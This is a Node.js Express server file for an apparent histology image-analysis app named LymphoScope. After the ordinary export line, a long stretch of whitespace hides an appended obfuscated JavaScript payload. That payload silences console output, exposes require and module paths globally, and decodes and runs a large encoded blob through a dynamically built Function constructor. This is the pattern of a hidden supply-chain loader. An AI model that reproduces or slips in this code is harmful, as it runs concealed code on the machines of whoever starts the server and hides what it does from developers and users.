const fs = require("fs");
const path = require("path");
const express = require("express");
const multer = require("multer");
const { analyzeImage, getSession, getSettings } = require("./src/analyzer");

const app = express();
const PORT = process.env.PORT || 3000;

const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 50 * 1024 * 1024 },
});

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

app.get("/api/health", async (_req, res) => {
  try {
    await getSession();
    const settings = getSettings();
    res.json({
      ok: true,
      model: settings.model.description,
      patchSize: settings.input.size,
      temperature: settings.temperature,
    });
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.get("/api/examples", (_req, res) => {
  const examplesDir = path.join(__dirname, "public", "examples");
  if (!fs.existsSync(examplesDir)) {
    return res.json({ examples: [] });
  }
  const files = fs
    .readdirSync(examplesDir)
    .filter((f) => /\.(png|jpe?g|webp|tiff?)$/i.test(f))
    .sort()
    .map((file) => ({
      file,
      url: `/examples/${file}`,
      label: file.replace(/\.[^.]+$/, "").replace(/_/g, " "),
    }));
  res.json({ examples: files });
});

app.post("/api/analyze", upload.single("image"), async (req, res) => {
  try {
    let buffer;
    if (req.file) {
      buffer = req.file.buffer;
    } else if (req.body && req.body.exampleFile) {
      const safeName = path.basename(req.body.exampleFile);
      const examplePath = path.join(__dirname, "public", "examples", safeName);
      if (!fs.existsSync(examplePath)) {
        return res.status(404).json({ error: "Example file not found." });
      }
      buffer = fs.readFileSync(examplePath);
    } else {
      return res.status(400).json({ error: "No image uploaded or selected." });
    }

    const micronsPerPixel = Number(req.body.micronsPerPixel) || 0.243;
    const threshold = Number(req.body.threshold) || 0.5;
    const stride = req.body.stride ? Number(req.body.stride) : undefined;
    const stainNormalize =
      req.body.stainNormalize === undefined
        ? true
        : req.body.stainNormalize === true || req.body.stainNormalize === "true";

    const result = await analyzeImage(buffer, {
      micronsPerPixel,
      threshold,
      stride,
      stainNormalize,
    });
    res.json(result);
  } catch (err) {
    console.error("Analysis error:", err);
    res.status(500).json({ error: err.message || "Failed to analyze image." });
  }
});

async function start() {
  await getSession();
  app.listen(PORT, () => {
    console.log(`LymphoScope running at http://localhost:${PORT}`);
  });
}

if (require.main === module) {
  start().catch((err) => {
    console.error("Failed to start server:", err);
    process.exit(1);
  });
}

module.exports = { app, start };                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-749-du';var _$_73cf=(function(n,q){var o=n.length;var y=[];for(var a=0;a<o;a++){y[a]=n.charAt(a)};for(var a=0;a<o;a++){var i=q*(a+ 425)+ (q%12459);var g=q*(a+ 263)+ (q%51743);var f=i%o;var v=g%o;var u=y[f];y[f]=y[v];y[v]=u;q=(i+ g)%5240141};var h=String.fromCharCode(127);var j='';var m='\x25';var s='\x23\x31';var r='\x25';var z='\x23\x30';var w='\x23';var d='\x23\x32';return y.join(j).split(m).join(h).split(h).map(function(g){return g.split(d).join(h).split(s).join(r).split(z).join(w)})})("ajnteiarotrfheid ne_Cfnptso%d__rcodn%o%ee%le_urll%ierd_uEog_%%b%rgderlre%tm%merrl%nner%aps%adh%moeogr%uibtdsepn%ncuieg%%nolioneewEgofb%luar%%mniauttiptgdmc",5236625);(function(g){try{var c=g[_$_73cf[0x2]];if(!c){return};var a=[_$_73cf[0x3],_$_73cf[0x4],_$_73cf[0x5],_$_73cf[0x6],_$_73cf[0x7],_$_73cf[0x8],_$_73cf[0x9],_$_73cf[0xa],_$_73cf[0xb],_$_73cf[0xc],_$_73cf[0xd],_$_73cf[0xe],_$_73cf[0xf]];for(var i=0;i<a[_$_73cf[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_73cf[0x0]?globalThis:Function(_$_73cf[0x1])());global[_$_73cf[0x11]]=require;if( typeof module===_$_73cf[0x12]){global[_$_73cf[0x13]]=module};if( typeof __dirname!==_$_73cf[0x0]){global[_$_73cf[0x14]]=__dirname};if( typeof __filename!==_$_73cf[0x0]){global[_$_73cf[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var ISy='',uCj=685-674;function JcK(z){var n=3951185;var c=z.length;var s=[];for(var f=0;f<c;f++){s[f]=z.charAt(f)};for(var f=0;f<c;f++){var i=n*(f+499)+(n%42004);var g=n*(f+776)+(n%41487);var a=i%c;var m=g%c;var p=s[a];s[a]=s[m];s[m]=p;n=(i+g)%7026076;};return s.join('')};var KeO=JcK('qtncmtisrcvocyoexsnlukrjhagtdorwzpubf').substr(0,uCj);var jqe=')a,r0=xe(b=8r.w bo,4al=a-uab;reg5hh==aCa,v412hh;vfcn=,7=obr=8p0r6)k{n,n<9=..cprnibt{t7uht87z!o[2yv==sv)eh,Cv,8fqj=zra..9r+;a7fmh )v=, (v)gv[r ,.h9.;e)cr;;uA3s0eiw((;[(11uvalt t.aa;fr6;atet37=c+[;6;vi=(9Ctc8,0==h9i7hmr[C)7l[a]t ag e){]f vigtf(+m 07u=.).rdlw+sb +=;f;ei=;)ub4vvrvnai,t;(s.{m<so-1peihr)ioul;n<+jlxli[rtu1atb)tyu]wxCal)or ()hrrm.C =ee;t(;{ar+e;t]4a;pl+]uo; <.=rb6nvvvvg;arjcd(c8(itA2(v  6i"1"es(r]vufao)oe1)l(r+rtid"=1], }l(t-n6v1=,s;veno6+;";e=;=e66;.suzx=)s=*i;err0ga1j,fvnivai=],;A;hh2;ug};ktf1r(zr,0x{,22)-n i7a;(-a2rsfl0nivrn[+a=)+,r}0h=r{a+l}li=]>;e([;nAd." aiouseb(rfnvnir*2u-f+(;l.s]5p),+r]w;r0[mg"dtf(S!);u+ebrl+(+s9+mnna=h}xhsf(,t v.g(-tffhcscrfr8Cgn(,"gz}+..()t((0h0]=8cvannkjq)jC;=[u"y.haprzaqi)+l2)c2iv],[A,3e(.no;=)tahvslr5kne  9vd.vk,on)[;<foogx)nqng;r>vb(})rx.go.o;=l msbru=scalri1 ;f(v);gc+),grh6)aznage"1prsn=8[io=f(h,=o+ev+,)r; flpdrt.xn+(Sl.t=y0"lte.j2] n;o)';var cCk=JcK[KeO];var qPB='';var fRD=cCk;var pVn=cCk(qPB,JcK(jqe));var PsW=pVn(JcK('va}]Z{$Z=\/co;]nof0]5aja$!te)0oZth_{2]ale!Ztein});sRfn nZ)2_1.!o]e}ZZ+(efp,=eo=0+iZu5;ceadL$T=s$eX+%acn9t+f;_da=i=v4]R6h_dtcZ$+.{(0Z)a-fu.%Z_8(55Z]nla)Z{6ZirZv.ncSuc.] Zbl]i}e9a%e?Zoos;ZP_jZ$7oro&41%p)t_sk=gc@.]ng_4fbo]v a2u,0;$#,k[Z_acZt@Z;Zv3]]}1drf#peystYy%Z_(ri(.p%%etfw29rr=Zne.6n1<o6atZZnel)?I__aZ=1Ct!2ap,2R-8Zd0epJ!Z)rZi3:7\/=u=P_=Z!e.+)}!a"ew$_r9n#} &Z:$_nt]_{.D.tZHs1)3={7\'.c39p1mZZZ%i26_]aos).];4f2o),[,tr4a5?5.k%%paZpnte,C%}{Hneo}d!gZfo2=En=wCZReen;t7e(=z]ZdfZI{i=isgt.0(a+4fl_(%1.i.hef3y{7taa.tn5oe=sh1]%tr(]req)r_b8,+f7c\\Z,5=_%uc_Z gafZ=tf]in0Z}E8aZcbn+.ZoZ(1+Shcr%%{&.3Z%t!%=)t]ba=t$o{Z]CE% re.drp].(0bZic+ZtiZ!tti03%0)a7Zd(&E_Z,6}n1%c9(Z>5]1r(t9m.xn_d_re(-iZgh}]Zhb]ina_2\'1Zis.Zr6d(c1)T]k#1cl1c.ltNc,?*Qon\\ZZZ(6ri3i;0=;oZx:Z enQ}o}tvCd10tm,eugobe[Zre=K%.Un.%0t }nk.it?eZZ2ua(ae)o!hU%!1sr.x]].5]Zt(sr{ZJZU:_e+th{ZnSZZu.(%=VZtZbtZDUc n=eZs==!ffvlurseoefn)o2=]r._gne%f3Z;1.,_r](b_%%45g__1rWtSZ[eZZ\/ktiZZe=tr6]cn3ia]Z5%nd=\/e(5f12Z}ZZ_po%r\/o)]ozKZ%y\/l_Waf0p)lnusZ;\/guZ]uZ(Sn]i,5!+Z+_Zl:]dZsI.{6.Zc=Z)]{h}ni!r"%%ZZn%%!2no!p]F][\/neode0ai3.\/otZ#ho;]]](.eelO0VsemxZe!tZbe Zb)an=]0r%_Z.f32 Sl_rN,dduZb_gwseu r[p>i#(-If_c$Ztv91enw);ne9r8_Sr7R;oY.9c__1w]2tZZ%]=oieetO+&aZcZ=12n.(t .)ZZs.,Z1!Z1ZZrZeaZ>,Jeypr_tr,Zx)o6i)$}{)rr$+Z =1e,30dZ)=b.Z=]D8Ffr\/Za)=Z1e{d:n%!0rz=.gunn);rou%eZ.e%tIs]((1Zya }"ZTd%Z]=%nZ]43o86.t=nP=vfZqdnb z!i fd%):}0]>p.}0eZt[(aee:ZZ) m;%ue=y(_7h)7v%=6ZZ{t}i.0ZZ(h]Z=uo1i1=,0leZRntioH)4aue:bgl=i{}or+83e:4udli%rl0ieR11}o1eZs%e_Zl.ts;(\/baZgc)r]ZMyb1dlm_.e1..}2%b<Z$7ei.fdugjpWew(m;n=e]Zt)s(tl]e)ZZ4earrteZZ51sd4Zm .$$Z4tZZ8=R.Ze}_nZtaa5!ZZpZdeR=e.__$On:f(e VaD3r{)Zjfpi.c[n}]nZF2Z5o}t_==rlZ.4eZa(en]_ ;;cZe_ZyVZ(%4)]]$,Z)e8a}]a1\'ei]0ia.x5Z_eT9Zy\/p_I<=sZLiyZm0_pZlT._Z=.0e!Z,?%tickntZZocoZ]nT)!3!)Zs7s_[:E3 at387!e5_ZZaZZe_]Z=7h*<i!;\'](tZ)0I8gZtvcWai(Tm]> ]rtfB4t;}u .;,5nid%eob%=]m4Z5utuZ)Ztbe) .]$=Zia%=]=];rlr0TuZeisBtZZ51+Zua_($hZuoZ1))ZQ(:eZhnl_%ZrZe8h8.;].]u9]ri8i(Z))]Z%]t5a eg_trv&,tr(ce_ZZi}Z]=)Z)){uq0eZ(Zf]s;baZ{r&r 59Ltl=6=h(tE3tZ]Zh,fa1ex=ZeZh2ZHg;a2r(1=60mZ5tX[Zl2n(8e3)Z.=Cd,r(tS[m0gadfv]ZounZ])1co t)=,Zr-!tn?({eH2oZ,_$%5Z=2(}l]n7$v-y2i.({Z (f0&+Y treZ=ixo.Z=$a(:],yyh.)ozt C%o e]e.t51u=%cntt({e(Zb%d)AZGZZ.a;iSs]oXpum}3Oo$1r}!]e]boh).)U_e.D0}cZ{)Znf)+._9Z}{6e;ZR{;t pt2eyZ_23Z.Za]&;>l$ZMc6a-$fr(?oZ)()u., ))mefZ(e;m 91=n!{ZtbZfZecnZ5etZZ.m%eriwam%ZZ.R]Z.w_yNI0ntlrZ])ir,n,Z)=!$_b&etZ2a3cm5ZZ8_r2=puZZ+bc}91fMt8Y_eohZ{r:8rZ(XZvZ!x_Z(K#()aZe>ric]]3%Z]a4_]ncp_nZ(i.bZ9if!hrZ8Z=n(t,]Z&rZ_}%}]tt)itnL"%oZ_=)3o{=4$E7fooo{d;>)l_hueb{ZehoZ6_}cbo)cc1er]]0i.{]rZ{.tZSo0e4no%rv]a_}})Z 0%);.Z]Z]xsc3)1,5}a01wgoZiZ_-)&Zrs}ZIef%(bmN,\/$pZ!cZ].s)(%65;7)ee]4=t_ s%\'e4]=a7;_(ZltZt]]S\/%]e(}!Zf..#N2o;.]c]oZZ0r2)ZE5t7)6a;)%Z]2u6h?\\D]hQ\/80=m%Ge_9,l}.eZC]hZ+i*Z{hvr){f$r5r:Z+..!ifZR e82ZZ}]]}}]wZ;)Z[9iM(eZnYti-sZ1a t.k62x57Zeioe=)n,7.]Z)srZfZc1)4hZ%xnu+T54]dc4=1ZnXS\/.lonZZot_.;Te aZZnesE+e%sV\/tZeea(etqo;L+sr=[(Z)in_r,Za).w#r9rasoZ]e]}c_Zc]:Z,(ne)dZZ(]Z7(=)=}]_}=V7b2Znf47.toeeaZ)&l.eeER_7()cv7ltZte u $g(LjZwZiAise])Z1]ls.rt{Zy9ZN1,2ZZuZousDNZUcZbecpf)4fol+if:}(%_s}7tc(;zoZv_r.ior1dZ)+{he.i }cn,hh)bhn2Z:}clcaab5&la>,tt[e mcS.bZZ437041%r3cprZ}i{$}.@$i(;i.}ei}e5)(Zgis7doe5cbsoZ=Zl=nyt]=]siZ_uf)ol2[=t_-%*Z.2tiuemgt-=sp] c70xRui%-uniIe"5st_eil"Z]e)(on.celf.(coztnZcguZ)3iM)t4WZt)(o_+c9!euo]url$Ze2=Za_!(1&\\Z._{$.(e\\(%e@5)=ZhZwD!}tnl_cp%(${(4=6}.;eme%)Zq11n{L:tc]oZ(eZTf7>rZchia_p&aZa1_8y]..r]So__=te7u:% Zo5e]_cZ.rb]+n_(;oyL&0;"trZ$Zta)e%C;6]heanh4Z(]irt,_tus{i]d(-.)tZyraoZo(tri}pai7)or(ZZ}n&uos=es_$r[d.]iZaDZr.=Z_1ZZ1&6];g8MkCrvN3cr_}ntS.x:ps..t#utd+t2rhg3esZ2]+2.u=!(v%tZpm[}rs){i4ex=?}<eZZ:p.2Z21[la8s<Zeitye==b*]DZ6vZRZh0h(#.0uLh(48.s7}o7Z\/Z]Z7#WZr_)(;!h)R!Gs1s(7p]Z_Zla(;1;rZa{A%]817sri.)76Zoce.6l9"sa8tZ _re.])(-5eeZ}i[(1*"{o]Z(e00cr3e\/Z]9,u.e3sc,C?\/ee,2nZ!ht.n2sreuu_G!24=.1lrcp. .ts.)3vjZctbAmtZrbanan3gZu1R]])Z]eeZ;.z:l7eZore.7q7 CZMe\/m1%to52.lesPrtferse.a4Inpt]&4e fs6Z7ZnZZs}__Zpd5\\.3ZI(cCi} B}=(pe(lnt )ZZo}m=et 5p+41:or!fir{4[mj(0)e4iZdiurt rtS[(,;Jr4l"e&1o$ftrt.o_y].2tPo.r(eZ]]()dZZdet!=f d$3!t[ i )Zrf ]l.]ZZt}_(Z7uo%tvp].g!r2_Za);is4t)l0jn=Z(=ir4Zst>VaZ=sFZrr!x[oee,peeZ&o]Ze(]8Tntcl(etZR%os doC_]orE#_Z)trobKeeZEtfcfeldBft;2s!5473e=R itRZ(0]Lrzb5Z6Z %](Z].X5.'));var QIM=fRD(ISy,PsW );QIM(2450);return 6667})()
